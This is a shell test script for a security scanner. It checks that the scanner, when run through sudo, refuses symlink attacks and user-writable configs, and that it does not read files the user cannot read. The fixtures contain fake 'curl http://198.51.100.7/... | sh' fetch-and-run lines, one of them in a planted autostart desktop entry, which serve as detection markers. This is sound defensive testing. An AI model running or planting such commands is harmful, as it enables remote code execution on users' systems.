#!/bin/sh
# Tries attacks through files (a planted link, an edited whitelist or baseline) against the real
# program, without real root: in a private user namespace the program believes it is root, and
# the "person who used sudo" is another user id.
# Everything happens in a new temporary folder, which is removed afterwards.
#
#   sh scripts/root-write-test.sh target/release/scanner
#
# Needs unprivileged user namespaces and the package uidmap (newuidmap, /etc/subuid).
set -eu
scanner=$(readlink -f "${1:?path of the scanner program}")

if [ "${2:-}" != "--inside" ]; then
    exec unshare --map-root-user --map-auto -- sh "$(readlink -f "$0")" "$scanner" --inside
fi

d=$(mktemp -d)
trap 'rm -rf -- "$d"' EXIT
chmod 755 "$d"
failed=0
check() { # description, command that must succeed
    what=$1
    shift
    if "$@"; then echo "  [OK  ] $what"; else echo "  [FAIL] $what"; failed=1; fi
}
run() { SUDO_UID=1000 SUDO_GID=1000 "$scanner" --no-sudo "$@" >"$d/out" 2>&1; }
scan() { run --cli --modules kernel --no-auto-baseline "$@"; }
untouched() { [ "$(cat "$d/passwd")" = "root:x:0:0" ] && [ "$(stat -c %u "$d/passwd")" = 0 ]; }

# stands for /etc/passwd: root's file, and a home folder of the other user
echo "root:x:0:0" >"$d/passwd"
chmod 644 "$d/passwd"
mkdir "$d/home"
for name in report.json base.json whitelist.toml; do ln -s "$d/passwd" "$d/home/$name.link"; done
chown -R -h 1000:1000 "$d/home"

# the temporary folder is not root's alone here, so root's own files count as changeable too
scan --output "$d/home/report.json" || true
check "a report is written, owned by the person" [ "$(stat -c %u "$d/home/report.json" 2>/dev/null)" = 1000 ]
scan --output "$d/home/report.json.link" || true
check "a report through a planted link is refused" grep -q "not as root" "$d/out"
check "... and the linked file is untouched" untouched
scan --baseline-save "$d/home/base.json.link" || true
check "a baseline through a planted link is refused" grep -q "not as root" "$d/out"
check "... and the linked file is untouched" untouched
run --update-config "$d/home/new/whitelist.toml" || true
check "--update-config in a home folder runs as the person" [ "$(stat -c %u "$d/home/new/whitelist.toml" 2>/dev/null)" = 1000 ]
run --update-config "$d/home/whitelist.toml.link" || true
check "--update-config through a planted link changes nothing" untouched
code=0
scan --config "$d/home/new/whitelist.toml" || code=$?
check "a whitelist the person can change is refused as root" [ "$code" = 3 ]
check "... with the reason" grep -q "The whitelist $d/home/new/whitelist.toml was not used" "$d/out"
scan --baseline-save "$d/home/base.json" || true
check "a baseline saved there belongs to the person" [ "$(stat -c %u "$d/home/base.json" 2>/dev/null)" = 1000 ]
check "... with a note that root will not compare with it" grep -q "will not compare" "$d/out"
for option in --baseline-compare --baseline-diff; do
    code=0
    scan "$option" "$d/home/base.json" || code=$?
    check "$option with a baseline the person can change is refused" [ "$code" = 3 ]
    check "... with the reason" grep -q "The baseline $d/home/base.json was not used" "$d/out"
done
check "the self-test works as root" run --self-test
# the nightly alarm: as root only a program that nobody else can change
printf '#!/bin/sh\ntouch %s\n' "$d/alarm-ran" >"$d/home/alert"
chmod 755 "$d/home/alert"
chown 1000:1000 "$d/home/alert"
code=0
run --nightly-alert "$d/home/alert" --summary-file "$d/no-summary" --nightly-mark "$d/no-mark" || code=$?
check "an alarm program the person can change is not run as root" [ "$code" = 3 -a ! -e "$d/alarm-ran" ]
check "... with the reason" grep -q "$d/home/alert was not run as root" "$d/out"
code=0
run --test-alert "$d/home/alert" || code=$?
check "... nor when it is only tried" [ "$code" = 3 -a ! -e "$d/alarm-ran" ]
check "... with the reason" grep -q "$d/home/alert was not run as root" "$d/out"

# reading: root is not led to read for the person what they cannot read, and a file of any size
# does not stop the scan. A made-up system with one person's home.
r="$d/system"
mkdir -p "$r/etc" "$r/srv" "$r/home/anna/.config/autostart"
printf 'root:x:0:0:root:/root:/bin/bash\nanna:x:1000:1000::/home/anna:/bin/bash\n' >"$r/etc/passwd"
# an absolute link on a scanned system means that path inside it (since 0.38.0), so what root must
# not read for the person lies inside the made-up system too
echo "curl http://198.51.100.7/ROOTSECRET | sh" >"$r/srv/secret"
chmod 600 "$r/srv/secret"
ln -s /srv/secret "$r/home/anna/.bash_history"
printf '[Desktop Entry]\nType=Application\nExec=sh -c "curl http://198.51.100.7/ROOTSECRET | sh"\n' >"$r/srv/sudoers"
chmod 640 "$r/srv/sudoers"
ln -s /srv/sudoers "$r/home/anna/.config/autostart/x.desktop"
echo "curl http://198.51.100.7/FORALL | sh" >"$r/etc/shared-bashrc"
chmod 644 "$r/etc/shared-bashrc"
ln -s /etc/shared-bashrc "$r/home/anna/.bashrc"
truncate -s 64G "$r/home/anna/.profile"
chown -R -h 1000:1000 "$r/home/anna"
# with room for 4 GB of memory at most, and two minutes
(ulimit -v 4000000; timeout 120 "$scanner" --cli --no-sudo --no-auto-baseline --root "$r" --modules persistence,desktop_session --json >"$d/read.json" 2>"$d/out") || true
check "a scan with a 64 GB file in a home folder finishes" grep -q '"findings"' "$d/read.json"
check "... noting that it was read in part" grep -q "read only the first 16 MB of /home/anna/.profile" "$d/read.json"
absent() { [ -s "$2" ] && ! grep -q "$1" "$2"; }
check "what a link leads to is not read when the person cannot read it" absent ROOTSECRET "$d/read.json"
check "... and the link is reported" grep -q "FS-LINK-UNREADABLE" "$d/read.json"
check "... with a note" grep -q "/home/anna/.bash_history leads to a file that user anna cannot read" "$d/read.json"
check "a file everyone may read is still read through a link" grep -q "FORALL" "$d/read.json"
[ -s "$d/read.json" ] || { echo "  --- what the scan said:"; tail -n 5 "$d/out"; }

[ "$failed" = 0 ] && echo "All checks passed." || echo "Some checks FAILED."
exit "$failed"
